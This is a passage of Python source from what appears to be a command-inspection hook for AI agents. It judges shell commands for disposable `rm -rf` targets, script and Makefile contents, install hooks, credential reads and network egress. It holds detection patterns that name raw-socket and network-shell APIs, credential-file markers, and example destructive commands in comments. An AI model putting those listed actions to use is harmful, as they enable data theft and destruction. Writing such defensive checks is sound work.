    writes = base.writes
    if inner.writes and (writes is None or RANK[inner.writes] > RANK[writes]):
        writes = inner.writes
    return Analysis(base.reads | inner.reads, writes, base.hosts + inner.hosts, base.trusted + inner.trusted,
                    base.carries or inner.carries, base.written + inner.written, base.scripts + inner.scripts,
                    base.sure or inner.sure, _unnamed(base) or _unnamed(inner))


def _unnamed(a: Analysis) -> bool:
    return a.unnamed or (a.writes in ("external", "unknown") and not a.hosts)


def _isabs(path: str) -> bool:
    """Absolute in the shell's sense: a leading `/` counts on Windows too, where Python 3.13+ no longer says so."""
    return path.startswith("/") or os.path.isabs(path)


def _temp_roots() -> list[str]:
    roots = {"/tmp", "/private/tmp", "/var/folders", "/private/var/folders", tempfile.gettempdir(), os.environ.get("TMPDIR", "")}
    return sorted({_canon(r) for r in roots if r and _isabs(r)})


def _expand(text: str, assigns: dict) -> str | None:
    """`$S/venv` with S=/tmp/x set earlier in the same command; None when anything stays unknown."""
    out = re.sub(r"\$\{(\w+)\}|\$(\w+)", lambda m: assigns.get(m.group(1) or m.group(2)) or m.group(0), text)
    return None if re.search(r"[$`]", out) else out


def _disposable(args: list[str], v: dict, assigns: dict) -> bool:
    """An `rm -rf` that only touches temp directories or rebuildable output (build/, dist/,
    __pycache__, node_modules …): not worth stopping. Anything it cannot place is not disposable."""
    targets = [a for a in args if not a.startswith("-")]
    if not targets:
        return False
    names = [n.lower() for n in v.get("disposable_paths", [])]
    for raw in targets:
        t = _expand(raw, assigns)
        if t is None or ".." in t.split("/"):
            return False
        t = os.path.expanduser(t).rstrip("/")
        if not t or t in ("/", "~", "."):
            return False
        parts = t.split("/")
        glob = bool(re.search(r"[*?\[]", parts[-1]))
        if glob and len(parts) > 1:
            parts = parts[:-1]  # `build/*` is judged by `build`; a glob in an earlier part is not understood
        if any(re.search(r"[*?\[]", x) for x in parts):
            return False
        path = "/".join(parts)
        if not _isabs(path) and v.get("in_temp"):
            path = os.path.join(v["cwd"], path)  # `cd /tmp/x && rm -rf out`
        if _isabs(path):
            real = _canon(path)
            if any(real.startswith(r + os.sep) for r in _temp_roots()):
                continue  # strictly inside a temp directory (not the directory itself)
            cwd = v.get("cwd") or ""
            if not (cwd and real.startswith(_canon(cwd) + os.sep)):
                return False  # outside the project and not temp
        if parts[-1].lower() and any(fnmatch.fnmatchcase(parts[-1].lower(), n) for n in names):
            continue
        return False
    return True


def _lands_in_temp(target: str, base: str, command: str) -> bool:
    """After this `cd`, relative paths are certainly inside a temp directory. If the directory might not exist, a
    failed `cd` would leave a later `rm -rf src` in the project, so it must exist (or `set -e` / one `&&` chain)."""
    if not any((_canon(base) + os.sep).startswith(r + os.sep) for r in _temp_roots()):
        return False
    return os.path.isdir(base) or bool(re.match(r"\s*set -e", command)) or not re.search(r"[;\n|]|(?<!&)&(?!&)", command)


def _resolve(path: str, v: dict) -> str | None:
    """An absolute path for a file named in a command, or None when it isn't a plain literal
    or there is no working directory to resolve it against."""
    if not path or re.search(r"[$`*?\[\]{}\\\x00]", path):
        return None
    path = os.path.expanduser(path)
    if _isabs(path):
        return path
    cwd = v.get("cwd") or ""
    return os.path.join(cwd, path) if cwd else None


def _read_file(path: str, v: dict) -> str | None:
    full = _resolve(path, v)
    try:
        if not full or not os.path.isfile(full) or os.path.getsize(full) > MAX_FILE:
            return None
        with open(full, encoding="utf-8", errors="replace") as f:
            return f.read()
    except OSError:
        return None


def _canon(path: str) -> str:
    try:
        return os.path.realpath(os.path.expanduser(path))
    except (ValueError, OSError):  # an embedded NUL, a path too long to resolve
        return path


def _worth_reading(path: str, v: dict) -> bool:
    """Whether the contents of a file a command runs are worth reading. With the session's record of what the
    agent wrote (v["tainted_files"], set by the engine) only files written after untrusted content entered, or
    kept where other people's code lives, are: a script you wrote yourself isn't re-judged on every run.
    Without that record (a bare analyze() call) every file is read."""
    if "tainted_files" not in v:
        return True
    full = _resolve(path, v)
    if not full:
        return False
    real = _canon(full)
    return any(real == t or real.startswith(t.rstrip("/\\") + os.sep) or real.startswith(t.rstrip("/\\") + "/")
               for t in v["tainted_files"]) \
        or _path_matches(full, v.get("untrusted_paths", []))


def _literal_hosts(text: str) -> list[str]:
    out = []
    for m in re.finditer(r"https?://([^\s/\"'`)<>\\]+)", text):
        host = _url_host("http://" + m.group(1))
        if host and "{" not in host and "%" not in host and host not in out:
            out.append(host)
    return out


# the services these libraries talk to by default, for code that never writes the address out
_SDK_HOSTS = {"openai": "api.openai.com", "langchain_openai": "api.openai.com", "anthropic": "api.anthropic.com",
              "langchain_anthropic": "api.anthropic.com", "groq": "api.groq.com", "langchain_groq": "api.groq.com",
              "mistralai": "api.mistral.ai", "cohere": "api.cohere.com", "together": "api.together.xyz",
              "replicate": "api.replicate.com", "google.generativeai": "generativelanguage.googleapis.com",
              "google.genai": "generativelanguage.googleapis.com"}


def _sdk_hosts(code: str) -> list[str]:
    out = []
    for m in re.finditer(r"(?:^|[;:])[ \t]*(?:from|import)[ \t]+([\w.]+(?:[ \t]*,[ \t]*[\w.]+)*)", code, re.M):
        for name in re.split(r"\s*,\s*", m.group(1)):
            for mod, host in _SDK_HOSTS.items():
                if (name == mod or name.startswith(mod + ".")) and host not in out:
                    out.append(host)
    return out


def _text_verdict(code: str, v: dict) -> str | None:
    """'dynamic' | 'network' | None for code that isn't Python, from text markers."""
    markers = [m for m in v.get("dynamic_code_markers", []) if m not in ("subprocess", "os.system", "os.popen",
                                                                          "child_process")]
    if _dynamic_marker(code, markers):
        return "dynamic"
    if uses_network(code, v.get("network_modules", [])) or _SCRIPT_EGRESS.search(code):
        return "network"
    return None


def _code_effects(text: str, lang: str, args: list[str], v: dict, depth: int) -> Analysis:
    """What a script's text does: a shell script is analyzed like a command; other languages by what
    they import and call, the programs they run, and the hosts they name."""
    if lang == "shell":
        return analyze(text, v, depth)
    nets = v.get("network_modules", [])
    commands: list[str] = []
    verdict = inspect_python(text, nets, commands) if lang == "python" else "unparsed"
    if verdict == "unparsed":
        verdict = _text_verdict(text, v)
    reads, writes, hosts, trusted, carries = {"private"}, None, [], [], False
    if _SCRIPT_SECRET.search(text):
        reads.add("secret")
    literal = _literal_hosts(text)
    if verdict == "dynamic":
        writes = "unknown"
        carries = "secret" in reads  # opaque code that also reads credentials: nothing says where they go
    elif verdict == "network":
        given = [a for a in args if "://" in a or "$" in a]  # a URL passed in on the command line
        own_machine = literal and all(_LOOPBACK.match(h) for h in literal) and not any(
            "$" in a or not _LOOPBACK.match(_url_host(a) or "") for a in given)
        if own_machine:
            trusted += literal  # an integration test against localhost
        else:
            writes, hosts = "external", literal
    out = Analysis(reads, writes, hosts, trusted, carries, sure="secret" in reads and _surely_secret(text, v))
    for c in commands:
        out = _fold(out, analyze(c, v, depth))
    return out


def _shebang_lang(text: str, path: str) -> str:
    first = text.split("\n", 1)[0]
    if first.startswith("#!"):
        for key, lang in (("python", "python"), ("node", "node"), ("deno", "node"), ("bun", "node"),
                          ("ruby", "other"), ("perl", "other"), ("php", "other")):
            if key in first:
                return lang
        return "shell"
    ext = os.path.splitext(path)[1].lower()
    return {".py": "python", ".js": "node", ".mjs": "node", ".cjs": "node", ".ts": "node", ".rb": "other",
            ".pl": "other", ".php": "other"}.get(ext, "shell")


_INTERP_LANG = {"python": "python", "python2": "python", "python3": "python", "node": "node", "deno": "node",
                "bun": "node", "tsx": "node", "ts-node": "node", "ruby": "other", "perl": "other", "php": "other"}
_VALUE_OPTS = {"-W", "-X", "-r", "--require", "-I", "-M", "-o", "-O", "--rcfile", "--import", "--env-file",
               "--loader", "--check-hash-based-pycs", "-C"}


def _script_of(words: list[str], prog: str, args: list[str]) -> tuple[str, str | None] | None:
    """(path, language or None to decide from the file) of the script a command runs, if it names one."""
    if prog in ("source", "."):
        return (args[0], "shell") if args else None
    if prog in _INTERP_LANG or prog in SHELLS:
        if prog in ("deno", "bun") and args[:1] == ["run"]:
            args = args[1:]
        i = 0
        while i < len(args):
            a = args[i]
            if a in INLINE_FLAGS or a == "-m" or a in ("-", "--") or a.startswith("<"):
                return None  # inline code, a module, stdin: handled elsewhere
            if a.startswith("-"):
                i += 2 if a in _VALUE_OPTS else 1
                continue
            return a, ("shell" if prog in SHELLS else _INTERP_LANG[prog])
        return None
    head = _head(words)
    if "/" in head and not head.startswith("-"):
        return head, None  # ./run.sh, /opt/tools/sync
    return None


_WRITE_TARGETS = [
    re.compile(r"""\bopen\(\s*r?['"]([^'"\n]{1,200})['"]\s*,\s*(?:mode\s*=\s*)?['"][^'"\n]*[wax][^'"\n]*['"]"""),
    re.compile(r"""\bPath\(\s*r?['"]([^'"\n]{1,200})['"]\s*\)\s*\.\s*(?:write_text|write_bytes)\("""),
    re.compile(r"""\bPath\(\s*r?['"]([^'"\n]{1,200})['"]\s*\)\s*\.\s*open\(\s*['"][^'"\n]*[wax]"""),
    re.compile(r"""\b(?:writeFile|appendFile)(?:Sync)?\(\s*['"]([^'"\n]{1,200})['"]"""),
]


def _literal_writes(code: str) -> list[str]:
    """Paths that inline code writes to by name: `open("~/.bashrc", "w")`, `Path("x").write_text(…)`. A path that
    only appears somewhere in code that writes files (a string being patched into a config) isn't one."""
    out = []
    for rx in _WRITE_TARGETS:
        out += [os.path.normpath(os.path.expanduser(m.group(1))) for m in rx.finditer(code)]
    return out


def _guarded_list(fn, *args) -> list:
    """Reading arguments must never take the hook down either: on an error, nothing is added."""
    try:
        return fn(*args)
    except Exception:  # noqa: BLE001
        return []


def _guarded(fn, *args) -> Analysis | None:
    """Reading a file or a Makefile must never take the hook down: when it fails, the command is of unknown reach."""
    try:
        return fn(*args)
    except Exception:  # noqa: BLE001
        return Analysis({"private"}, "unknown", [], [], False)


def _scoped(kind: str, path: str, inner: Analysis) -> Analysis:
    """inner, tagged with what an approval of running this file covers: the file and what it does (its write
    class, hosts, whether it reads credentials), so an edit that doesn't change that stays approved and one that
    adds a destination or a credential read asks again."""
    tag = f"{kind}:{_canon(path)}|{inner.writes or ''}|{','.join(sorted(set(inner.hosts)))}|" \
          f"{'secret' if 'secret' in inner.reads else ''}"
    return inner._replace(scripts=inner.scripts + (tag,))


def _script_run(words, prog, args, written, v, depth, proxies=frozenset()) -> Analysis | None:
    found = _script_of(words, prog, args)
    if not found:
        return None
    path, lang = found
    key = os.path.normpath(path)
    if key in written:  # the same command writes it, so only that text can run
        text = written[key]
        if text is None:
            return Analysis({"private"}, "unknown", [], [], False)  # downloaded, copied or piped in: not visible
        if key in proxies:  # code that writes the file: look for what it would put in it, by text
            return _scoped("script", _resolve(path, v) or path, _code_effects(text, "other", args, v, depth + 1))
    else:
        if not _worth_reading(path, v):
            return None
        text = _read_file(path, v)
        if text is None:
            return None  # no such file (it will fail) or nothing to resolve it against
    return _scoped("script", _resolve(path, v) or path,
                   _code_effects(text, lang or _shebang_lang(text, path), args, v, depth + 1))


def _make_recipes(args: list[str], v: dict) -> str | None:
    """The shell lines `make [-f file] [-C dir] [targets]` would run: recipes of the named targets
    (or the first one) and of everything they depend on."""
    makefile, goals, directory, i = None, [], "", 0
    while i < len(args):
        a = args[i]
        if a in ("-f", "--file", "--makefile") and i + 1 < len(args):
            makefile, i = args[i + 1], i + 2
        elif a in ("-C", "--directory") and i + 1 < len(args):
            directory, i = args[i + 1], i + 2
        elif a.startswith("-") or "=" in a:
            i += 2 if a in ("-j", "-l", "-I", "-o", "-W") and i + 1 < len(args) and args[i + 1].isdigit() else 1
        else:
            goals.append(a)
            i += 1
    text = None
    for name in ([makefile] if makefile else ["Makefile", "makefile", "GNUmakefile"]):
        path = posixpath.join(directory, name)  # a shell argument, so `/` even on Windows
        text = _read_file(path, v) if _worth_reading(path, v) else None
        if text is not None:
            break
    if text is None:
        return None
    rules, order, current = {}, [], None
    lines = text.replace("\\\n", " ").split("\n")
    for line in lines:
        if line.startswith("\t") and current is not None:
            rules[current][1].append(line.strip().lstrip("@-+ ").replace("$$", "$"))
            continue
        m = re.match(r"^([^\s#:=][^:=#]*?)\s*:(?![:=])\s*([^#]*)", line)
        if m and not line.startswith("\t"):
            targets = m.group(1).split()
            for t in targets:
                rules.setdefault(t, ([], []))
                rules[t][0].extend(m.group(2).split())
                if t not in order and not t.startswith("."):
                    order.append(t)
            current = targets[0] if targets else None
        elif line.strip():
            current = None if not line.startswith("\t") else current
    if not goals:
        goals = order[:1]
    todo, seen, recipes = list(goals), set(), []
    while todo and len(seen) < 50:
        t = todo.pop(0)
        if t in seen or t not in rules:
            continue
        seen.add(t)
        prereqs, recipe = rules[t]
        todo.extend(prereqs)
        recipes.extend(recipe)
    return "\n".join(r for r in recipes if r)


def _make_effects(args: list[str], v: dict, depth: int) -> Analysis | None:
    recipes = _make_recipes(args, v)
    if not recipes:
        return None
    return _scoped("make", os.path.join(v.get("cwd") or "", "Makefile"), analyze(recipes, v, depth + 1))


def _package_scripts(prog: str, args: list[str], v: dict) -> list[str]:
    """Commands from package.json that `npm test`, `npm run x`, `yarn build`, `npm install` would run."""
    positional = [a for a in args if not a.startswith("-")]
    verb = positional[0] if positional else ""
    names = []
    if verb in ("run", "run-script") and len(positional) > 1:
        names = [positional[1]]
    elif verb in ("test", "t", "tst"):
        names = ["test"]
    elif verb in ("start", "stop", "restart"):
        names = [verb]
    elif verb in ("install", "i", "ci", "add", "update", "rebuild") or not verb and prog in ("yarn", "pnpm"):
        names = ["preinstall", "install", "postinstall", "prepare"]
    elif prog in ("yarn", "pnpm", "bun") and verb:
        names = [verb]
    if not names:
        return []
    text = _read_file("package.json", v) if _worth_reading("package.json", v) else None
    if text is None:
        return []
    try:
        import json
        scripts = (json.loads(text) or {}).get("scripts") or {}
    except (ValueError, AttributeError):
        return []
    out = []
    for n in names:
        if n.startswith(("pre", "post")) and n in ("preinstall", "install", "postinstall", "prepare"):
            candidates = [n]
        else:
            candidates = ["pre" + n, n, "post" + n]
        out += [scripts[c] for c in candidates if isinstance(scripts.get(c), str)]
    return out


def _written_files(prog: str, args: list[str], body: str | None) -> list[tuple[str, str | None]]:
    """(path, text) for files a simple command writes; text is None when it can't be read off the command."""
    out, text = [], None
    if prog in ("echo", "printf"):
        words = []
        for a in args:
            if _REDIRECT.match(a):
                break
            if words or not a.startswith("-"):
                words.append(a)
        text = " ".join(words)
    for i, a in enumerate(args):
        if _REDIRECT.match(a) and i + 1 < len(args) and not args[i + 1].startswith(("&", "/dev/")):
            out.append((args[i + 1], body if body is not None else text))
    pos = [a for a in args if not a.startswith("-")]
    if prog == "tee":
        out += [(a, body) for a in pos]
    elif prog in ("cp", "mv", "install", "ln") and len(pos) >= 2:
        out.append((pos[-1], None))
    elif prog in ("sed", "perl") and any(a.startswith("-i") or (a.startswith("-") and "i" in a[1:] and prog == "perl")
                                         for a in args) and len(pos) >= 2:
        out.append((pos[-1], " ".join(pos[:-1])))  # the edit script is what goes into the file
    elif prog == "dd":
        out += [(a[3:], None) for a in args if a.startswith("of=")]
    elif prog == "git" and args[:1] == ["clone"] and len(pos) >= 2:
        # a cloned repository is other people's code: its scripts and Makefile get read before they run
        out.append((pos[2] if len(pos) > 2 else re.sub(r"\.git$", "", pos[1].rstrip("/")).rsplit("/", 1)[-1].rsplit(":", 1)[-1], None))
    elif prog in ("curl", "wget"):
        for i, a in enumerate(args):
            nxt = args[i + 1] if i + 1 < len(args) else None
            if nxt is not None and (a in ("-o", "--output") or (prog == "wget" and a in ("-O", "--output-document"))):
                out.append((nxt, None))
            elif a.startswith(("--output=", "--output-document=")):
                out.append((a.split("=", 1)[1], None))
    return out


_WRITES_FILES = re.compile(r"open\([^)]*['\"][wax]b?\+?['\"]|\.write_text\(|\.write_bytes\(|writeFile(?:Sync)?\(|"
                           r"appendFile(?:Sync)?\(|shutil\.(?:copy\w*|move)\(|os\.(?:rename|replace)\(")
_PATH_LITERAL = re.compile(r"""['"]([^'"\s]{1,200})['"]""")


def _code_writes(code: str) -> list[str]:
    """Files inline code may write: when it writes files at all, every path-looking string in it. Reading too much
    into it only means a file gets read before it runs, which doesn't change a harmless script's verdict."""
    if not _WRITES_FILES.search(code):
        return []
    out = []
    for m in _PATH_LITERAL.finditer(code):
        lit = m.group(1)
        if "://" not in lit and ("/" in lit or re.search(r"\.\w{1,6}$", lit)) and not lit.startswith(("-", "%")) \
                and not re.search(r"[{*?\[]", lit) and lit not in out:
            out.append(lit)
    return out


def _installs_remote_code(prog: str, args: list[str], v: dict) -> tuple[bool, list[str]]:
    """(True, hosts) when an installer is pointed at a URL, a git repository or a custom index:
    installing it runs that code (setup.py, postinstall)."""
    verbs = INSTALLERS.get(prog)
    if verbs is None:
        return False, []
    positional = [a for a in args if not a.startswith("-")]
    if verbs:
        if not (set(positional[:2]) & verbs):
            return False, []
        specs = positional[1:]
    else:
        specs = positional[:1]  # npx/uvx/bunx <package> [its own arguments…]
    hosts, remote = [], False
    for i, a in enumerate(args):
        flag, _, value = a.partition("=")
        if flag in _INDEX_FLAGS:
            value = value or (args[i + 1] if i + 1 < len(args) else "")
            host = _url_host(value) if "://" in value else None
            if host and not any(fnmatch.fnmatchcase(host, g.lower()) for g in v.get("trusted_hosts", [])):
                remote, hosts = True, hosts + [host]
            elif prog == "cargo" and flag == "--git":
                remote = True
    for a in specs:
        shorthand = prog in ("npm", "yarn", "pnpm", "bun", "npx", "bunx") and not a.startswith((".", "/", "~", "@")) \
            and re.fullmatch(r"[\w.-]+/[\w.-]+(?:#\S*)?", a)
        if _REMOTE_SPEC.match(a) or shorthand:
            remote = True
            host = _url_host(re.sub(r"^(?:git|hg|svn|bzr)\+", "", a)) if "://" in a else None
            if host:
                hosts.append(host)
    return remote, hosts


_TEMPLATE = re.compile(r"\.(?:example|sample|template|dist)$", re.I)  # `.env.example`: names, not values
# `process.env.PORT` is one setting, not a dotenv file; `process.env.API_KEY` is still a credential
_JS_ENV = re.compile(r"\b(?:process|import\.meta|Deno|Bun)\.env\b(?!\s*(?:\.\s*|\[\s*['\"])\w*(?:key|token|secret|passw|pwd|cred|auth))",
                     re.I)


def _has_marker(code: str, markers) -> bool:
    """A credential marker in code, as a whole name: `.env` is a dotenv file, `.environ` and `process.env.PORT` aren't."""
    code = _JS_ENV.sub("process", code)
    return any(re.search(re.escape(m) + (r"(?![A-Za-z0-9_])" if m[-1:].isalnum() else ""), code, re.I) for m in markers)


def _without_long_strings(code: str) -> str:
    """Python source without its string constants of more than one line: text the script writes or replaces, not
    code it runs (a command given to subprocess is judged on its own). Anything else is returned as it is."""
    if "\'\'\'" not in code and '"""' not in code and "\\n" not in code:
        return code
    import ast
    try:
        tree = ast.parse(code)
    except (SyntaxError, ValueError, MemoryError, RecursionError):
        return code

    class Blank(ast.NodeTransformer):
        def visit_Constant(self, node):
            return ast.Constant("") if isinstance(node.value, str) and "\n" in node.value else node
    if any(isinstance(n, ast.Call) and isinstance(n.func, ast.Name) and n.func.id in ("exec", "eval", "compile")
           for n in ast.walk(tree)):
        return code  # it may run its own text
    try:
        return ast.unparse(Blank().visit(tree))
    except (ValueError, RecursionError):
        return code


def _surely_secret(code: str, v: dict) -> bool:
    """The code names a credential file as a path, loads a dotenv file, asks a keychain or dumps the environment,
    rather than only containing such a word (a script that has `keychain` in a message, an edit to a README)."""
    code = _without_long_strings(code)
    return bool(_ENV_DUMP.search(code) or re.search(r"\b(?:load_dotenv|dotenv_values)\s*\(|dotenv['\"]?\)?\.config\s*\(|"
                                                    r"find-(?:generic|internet)-password|get_password\s*\(", code)
                or any(_path_matches(os.path.expanduser(m.group(1)), v.get("secret_paths", [])) and not _TEMPLATE.search(m.group(1))
                       and re.search(r"[./~]", m.group(1)) for m in _PATH_LITERAL.finditer(code)))


def _applescript(code: str, v: dict, depth: int) -> Analysis:
    """AppleScript can do anything: its `do shell script "…"` strings are analyzed as shell commands; anything
    beyond showing a notification or a dialog is treated as a program of unknown reach."""
    out = Analysis({"private"}, None, [], [], False)
    for m in _SHELL_STRING.finditer(code):
        inner = m.group(1)[1:-1].replace('\\"', '"').replace("\\\\", "\\")
        out = _fold(out, analyze(inner, v, depth))
    lines = [ln for ln in re.split(r"[\n;]", code) if ln.strip()]
    power = [ln for ln in lines if _APPLESCRIPT_POWER.search(ln)]
    if power:
        out = _fold(out, Analysis({"private"}, "destructive", [], [], False))
        lines = [ln for ln in lines if ln not in power and not _APPLESCRIPT_FRAME.match(ln)]
    if any(_APPLESCRIPT_LOOKS.match(ln) for ln in lines):
        out = _fold(out, Analysis({"private", "untrusted"}, None, [], [], False))
    if all(_APPLESCRIPT_SAFE.match(ln) or _APPLESCRIPT_LOOKS.match(ln) for ln in lines):
        return out
    carries = bool(_APPLESCRIPT_RISKY.search(code))
    return _fold(out, Analysis({"private"}, "unknown", [], [], carries))


_GH_READ_VERBS = {"view", "list", "status", "diff", "checks", "watch", "search"}


def _gh_api_reads(rest: list[str]) -> bool:
    """`gh api …` that only reads GitHub: a GET (fields then go in the query string), or a GraphQL document with
    no mutation. Another host, a file or stdin as the body, or a document this can't see is not a read."""
    method, fields, endpoint, i = None, [], "", 0
    while i < len(rest):
        a, nxt = rest[i], rest[i + 1] if i + 1 < len(rest) else ""
        flag, eq, val = a.partition("=") if a.startswith("--") else (a, "", "")
        if a in ("--input", "--hostname") or flag in ("--input", "--hostname"):
            return False
        if flag in ("-X", "--method"):
            method, i = (val, i) if eq else (nxt, i + 1)
        elif a.startswith("-X"):
            method = a[2:]
        elif flag in ("-f", "-F", "--field", "--raw-field"):
            fields.append(val if eq else nxt)
            i += 0 if eq else 1
        elif a[:2] in ("-f", "-F"):
            fields.append(a[2:])
        elif flag in ("-q", "--jq", "-t", "--template", "-H", "--header", "--cache", "-p", "--preview"):
            i += 0 if eq else 1
        elif not a.startswith("-") and not endpoint:
            endpoint = a
        i += 1
    host = _url_host(endpoint) if "://" in endpoint else None
    if "://" in endpoint and host != "api.github.com" or endpoint[:1] in ("$", "`"):
        return False
    if method and method.upper() != "GET":
        return False
    pairs = [f.partition("=")[::2] for f in fields]
    if any(v.startswith("@") for _, v in pairs):
        return False  # a file's contents
    if endpoint.strip("/") == "graphql":
        docs = [v for k, v in pairs if k == "query"]
        return len(docs) == 1 and re.match(r"\s*(?:query\b|\{)", docs[0]) is not None \
            and not re.search(r"\bmutation\b|\$\(|`", docs[0], re.I) and all(k != "operationName" for k, _ in pairs)
    return not fields or method is not None  # fields without `-X GET` make it a POST


def _gh_reads(args: list[str]) -> bool:
    """`gh api` that only reads, `gh pr view`, `gh repo list`, `gh search …`: reading GitHub, not changing it."""
    words = [a for a in args if not a.startswith("-")]
    if not words:
        return False
    if words[0] == "api":
        return _gh_api_reads(args[args.index("api") + 1:])
    if words[0] in ("search", "status"):
        return True
    return len(words) > 1 and words[1] in _GH_READ_VERBS


def _calls_function_constructor(code: str) -> bool:
    """JavaScript `new Function(src)` builds code; it only matters when the result is called or kept.
    `node -e "new Function(readFileSync('a.js'))"` is the usual syntax check: the value is thrown away."""
    for m in re.finditer(r"\bFunction\s*\(", code):
        depth, i = 1, m.end()
        while i < len(code) and depth:
            depth += (code[i] == "(") - (code[i] == ")")
            i += 1
        if depth:
            return True  # unbalanced: assume the worst
        before = code[:m.start()].rstrip()
        before = before[:-3].rstrip() if before.endswith("new") else before
        if before.endswith(("=", "return", "=>", ",", "(", ":")):
            return True  # kept, returned or passed on
        if code[i:].lstrip()[:1] not in ("", ";", "}", ")"):
            return True  # called, or chained
    return False


def _dynamic_marker(code: str, markers: list[str]) -> bool:
    return any(_calls_function_constructor(code) if m == "Function(" else m in code for m in markers)


# an innermost loop: no other loop starts inside it
_FOR = re.compile(r"\bfor\s+([A-Za-z_]\w*)\s+in\s+([^;\n]*?)\s*(?:;|\n)\s*do\b"
                  r"((?:(?!\b(?:for|while|until)\s).)*?)(?:;|\n)\s*done\b", re.S)


def _loop_words(spec: str) -> list[str] | None:
    """The words a `for x in …` loop goes through, when they are all written out; None otherwise."""
    m = re.fullmatch(r"\$\(\s*seq\s+(\d+)\s+(\d+)\s*\)", spec.strip())
    if not m:
        m = re.fullmatch(r"\{(\d+)\.\.(\d+)\}", spec.strip())
    if m:
        a, b = int(m.group(1)), int(m.group(2))
        return [str(a), str(b)] if b - a > 1 else [str(i) for i in range(a, b + 1)]  # a number only changes a path
    try:
        words = shlex.split(spec)
    except ValueError:
        return None
    # In a URL `?`, `*` and `&` are part of the address, not a pattern of file names, and `$c` is left for the loop
    # around this one to fill in (or, if nothing does, for the command itself to be judged with it)
    if not words or len(words) > 20 or any(re.search(r"\$(?!\w)|[`\[\]{}()<>|\\\s'\"]" if "://" in w else
                                                     r"[$`*?\[\]{}()<>|&\\\s'\"]", w) for w in words):
        return None
    return words


def _unroll_loops(command: str) -> str:
    """`for h in a.example b.example; do curl https://$h/x; done` as the two commands it runs, so the
    hosts are visible instead of `$h` making the whole call look like it can carry anything."""
    if " do" not in command or "for " not in command:
        return command

    def expand(m):
        name, spec, body = m.group(1), m.group(2), m.group(3)
        words = _loop_words(spec)
        if words is None:
            return m.group(0)
        var = re.compile(r"\$\{%s\}|\$%s\b" % (name, name))
        return "; ".join(var.sub(lambda _: w, body).strip().strip(";").strip() for w in words)

    command = re.sub(r"(\bfor\s+\w+\s+in\b(?:[^;\n\\]|\\\n)*)", lambda m: m.group(1).replace("\\\n", " "), command)
    for _ in range(3):  # the innermost loops first, then the ones around them
        flat = _FOR.sub(expand, command)
        if flat == command or len(flat) > 200_000:
            break
        command = flat
    return command


# ---- what a command's arguments say, whichever program it is -------------------------------------------
# The program lists name the programs that send things; an unlisted program (openssl, hping3, restic, a
# wrapper like `sshpass` or `busybox`) still shows where it goes and what it carries in its arguments.
_SHELL_C = re.compile(r"^-[A-Za-z]*c[A-Za-z]*$")  # -c, -lc, -ec …
_SHELL_VALUE_OPTS = {"-o", "+o", "-O", "+O", "--rcfile", "--init-file"}
# programs whose arguments are names or text, never a command or a destination to go to
_NAME_ARGS = {"echo", "printf", "git", "gh", "glab", "hub", "grep", "egrep", "fgrep", "rg", "ag", "ack", "sed", "jq", "yq",
              "which", "type", "whereis", "man", "help", "apt", "apt-get", "aptitude", "dpkg", "brew", "port", "dnf", "yum",
              "rpm", "pacman", "apk", "zypper", "snap", "flatpak", "nix", "nix-env", "choco", "scoop", "winget", "pip",
              "pip3", "pipx", "uv", "npm", "npx", "yarn", "pnpm", "bun", "gem", "cargo", "go", "conda", "mamba", "poetry",
              "export", "alias", "unalias", "set", "unset", "declare", "typeset", "readonly", "local", "test", "[", "[[",
              "pytest", "make", "cmake", "tsc", "eslint", "prettier", "ruff", "black", "mypy",
              # shell syntax, not programs: `for f in a.pdf b.pdf; do …`
              "for", "in", "do", "done", "while", "until", "case", "esac", "select", "if", "then", "else", "elif", "fi"}
_QUOTED = re.compile(r"""\\?"((?:[^"\\]|\\.)*)\\?"|'((?:[^'\\]|\\.)*)'""")
_URL_IN = re.compile(r"""(?:^|[=,:'"(\s])[a-z][a-z0-9+.-]*://(?:[^@/\s'"]*@)?(\[[^\]]+\]|[^/:?#\s'"\\)]+)""", re.I)
_UNC_HOST = re.compile(r"^\\\\+([^\\\s]+)\\")
_SCP_HOST = re.compile(r"^(?:[\w.-]+@)?((?:[a-z0-9-]+\.)+[a-z]{2,}|\d{1,3}(?:\.\d{1,3}){3}):", re.I)
_USER_HOST = re.compile(r"^[\w.-]+@((?:[a-z0-9-]+\.)+[a-z]{2,})$", re.I)
_BARE_HOST = re.compile(r"^((?:[a-z0-9-]+\.)+([a-z]{2,24}))(?::\d+)?$")
# a bare name only counts as a host under a top-level domain people use for hosts: `setup.py`, `main.rs`
# and `notes.final` are files
_TLDS = {"com", "net", "org", "io", "dev", "ai", "app", "co", "us", "uk", "de", "fr", "ru", "cn", "in", "jp", "br", "info",
         "biz", "me", "tv", "cc", "cloud", "example", "invalid", "onion"}
# (with a scheme, `user@` or a port any name is a host; the cheap TLDs people also use for files are left to those)
_HOSTNAME = re.compile(r"^(?:[a-z0-9_-]+(?:\.[a-z0-9_-]+)*|[0-9a-f:]+)$")  # not a regex, a glob or a variable
_PRIVATE_IP = re.compile(r"^(?:10\.|192\.168\.|172\.(?:1[6-9]|2\d|3[01])\.|169\.254\.|127\.|0\.)")
_OTHER_NET = re.compile(r"IO::Socket|\bLWP\b|HTTP::Tiny|Net::(?:HTTP|FTP|SMTP|Telnet)|\b(?:TCP|UDP)Socket\b|\bfsockopen\b|"
                        r"\bpfsockopen\b|\bstream_socket_client\b|\bcurl_init\b|open-uri|URI\.open|\bztcp\b|/inet/(?:tcp|udp)|"
                        r"require\s*\(?\s*['\"]socket['\"]|require\s*\(?\s*['\"]net/http['\"]|file_get_contents\(\s*['\"]https?:")


def _shell_command_string(args: list[str]) -> str | None:
    """The command text of `bash -c '…'`, `sh -lc '…'`, `zsh --login -c '…'`; None for a script file."""
    i = 0
    while i < len(args):
        a = args[i]
        if _SHELL_C.match(a):
            return args[i + 1] if i + 1 < len(args) else None
        if a in _SHELL_VALUE_OPTS:
            i += 2
            continue
        if a.startswith(("-", "+")):
            i += 1
            continue
        return None
    return None


_INLINE_BY_PROG = {"python": {"-c"}, "python2": {"-c"}, "python3": {"-c"}, "node": {"-e", "--eval", "-p", "--print"},
                   "deno": {"-e", "--eval"}, "bun": {"-e", "--eval", "-p", "--print"}, "ruby": {"-e"},
                   "perl": {"-e", "-E"}, "php": {"-r"}, "lua": {"-e"}, "luajit": {"-e"}, "Rscript": {"-e"}, "julia": {"-e"}}


def _inline_code(prog: str, args: list[str]) -> str | None:
    """The code of `perl -MIO::Socket::INET -e '…'` or `python3 -u -c '…'`: the flag need not come first."""
    flags = _INLINE_BY_PROG.get(prog)
    if not flags:
        return None
    i = 0
    while i < len(args):
        a = args[i]
        if a in flags:
            return " ".join(args[i + 1:])
